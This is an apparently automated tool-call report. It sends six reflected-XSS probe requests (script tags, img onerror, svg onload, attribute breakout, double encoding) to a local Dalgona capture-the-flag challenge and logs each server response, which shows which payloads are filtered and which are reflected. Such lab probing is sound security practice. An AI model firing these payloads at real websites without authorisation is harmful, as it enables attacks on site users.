# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: xss_probes_6
- **Call ID**: 3Iyz0FbpGImbF9gEjqe946HPBWQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32836
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=test123abc
    /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
    /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
    /page?name=%22%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
    /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/6] /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 912 bytes
[info] [3/6] /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 927 bytes
[info] [1/6] /page?name=test123abc -> Status: 200, Size: 905 bytes
[info] [4/6] /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 920 bytes
[info] [5/6] /page?name=%22%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 914 bytes
[info] [6/6] /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E -> Status: 200, Size: 930 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2787524760.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 912 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:22:52 GMT
Content-Length: 912


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<>alert('XSS')</>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 927 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:22:52 GMT
Content-Length: 927


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<img src=x onerror=alert('XSS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=test123abc
Status: 200
Size: 905 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:22:52 GMT
Content-Length: 905


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="test123abc">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 920 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:22:52 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert('XSS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%253Cscript%253Ealert%2528%2527XSS%2527%2529%253C%252Fscript%253E
Status: 200
Size: 930 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:22:52 GMT
Content-Length: 930


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="%3C%3Ealert%28%27XSS%27%29%3C%2F%3E">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%22%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 914 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 03:22:52 GMT
Content-Length: 914


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><>alert('XSS')</>">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3...   200      912       
[info] 3      /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%...   200      927       
[info] 1      /page?name=test123abc                              200      905       
[info] 4      /page?name=%3Csvg%2Fonload%3Dalert%28%27XSS%2...   200      920       
[info] 6      /page?name=%253Cscript%253Ealert%2528%2527XSS...   200      930       
[info] 5      /page?name=%22%3E%3Cscript%3Ealert%28%27XSS%2...   200      914       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
